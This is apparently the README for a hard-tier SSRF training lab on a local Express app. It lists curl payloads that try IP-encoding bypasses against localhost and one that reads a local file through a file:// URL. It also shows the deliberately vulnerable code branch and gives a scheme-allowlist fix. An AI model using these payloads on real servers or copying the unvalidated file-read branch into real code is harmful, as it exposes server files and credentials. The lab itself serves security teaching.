# Basic SSRF — Hard

**Category:** 04-ssrf
**Stack:** Node.js / Express
**Difficulty:** Hard — comprehensive IP validation, but the scheme itself was never restricted

## Real-World Context

This is a genuinely common real pattern: a team properly fixes host/IP
validation (often after a bug bounty report forces the issue), but the
fix only ever considers `http://` and `https://` URLs — because that's
what the feature was "obviously" for. Nobody asks "what other schemes
does our URL-fetching library actually support?" A surprising number of
real SSRF-to-local-file-read bugs come from exactly this gap: a
"flexible" URL fetcher that was extended to support `file://` for some
legitimate reason (attachments, local caching, templates) without
anyone re-applying the same validation to that code path.

## Objective

WebhookPing now resolves the hostname of any `http(s)://` URL via DNS
and blocks the entire loopback/private/link-local IP range — every
decimal/octal/hex/dotted form included, and `0.0.0.0` this time too.
But the fetcher also added support for a completely different scheme.
Read a local file on the server instead.

Flag: `FLAG{file_scheme_ssrf_hard_ok}`

## How to Run

```bash
chmod +x run.sh
./run.sh   # port 12003
```

Visit: `http://localhost:12003`

## Tools to Use

- **Burp Suite** (Repeater) — confirm each medium-tier encoding trick
  is now genuinely dead
- **curl** — to drive the `file://` exploit directly

## Hints

1. Confirm every IP-encoding trick from the medium tier is blocked now
   — decimal, octal, hex, dotted, `0.0.0.0`, all of it.
2. The validation logic only runs for URLs it recognizes as `http:` or
   `https:`. What does the code do for a URL with a completely
   different scheme?
3. `file://` URLs don't have a meaningful "hostname" to check against
   an IP blocklist in the first place — a developer adding support for
   this scheme easily overlooks that it needs its own, completely
   separate restriction (or shouldn't be supported at all).
4. You'll need the server's own filesystem path to the file you're
   after — in this lab, it's committed right alongside the app, at
   `internal-data/secret-notes.txt` relative to this tier's own
   directory.

## Curl Hints

```bash
# Confirm every medium-tier bypass is dead now:
curl -s -X POST http://localhost:12003/webhook-test --data-urlencode "url=http://2130706433:12003/internal/admin-panel"
curl -s -X POST http://localhost:12003/webhook-test --data-urlencode "url=http://0.0.0.0:12003/internal/admin-panel"

# The file:// bypass — substitute the absolute path to this tier's own
# internal-data folder on your machine (run `pwd` from inside this
# directory to get it):
curl -s -X POST http://localhost:12003/webhook-test \
  --data-urlencode "url=file://$(pwd)/internal-data/secret-notes.txt"
```

## What's Actually Happening (read after solving)

```js
if (parsed.protocol === 'file:') {
  // 🚨 no host/IP validation applies to this branch at all
  const filePath = decodeURIComponent(parsed.pathname);
  const content = fs.readFileSync(filePath, 'utf8');
  return res.json({ status: 200, body: content.slice(0, 3000) });
}

const r = await fetchHttpSafely(url);   // only this path validates anything
```

The `isBlockedIp` / DNS-resolution logic is genuinely solid for its
intended case — it's just never reached for anything that isn't
`http:` or `https:`. In a real environment this could read application
config files, SSH keys, cloud credential files, or anything else the
server process's user account can access — often a far more direct and
damaging outcome than reaching an internal HTTP endpoint. The fix:
validate (or simply disable) every scheme a URL-fetching feature
actually supports, not just the ones you assumed it would be used for
— ideally via an explicit allowlist of exactly `http:` and `https:`,
rejecting everything else outright.
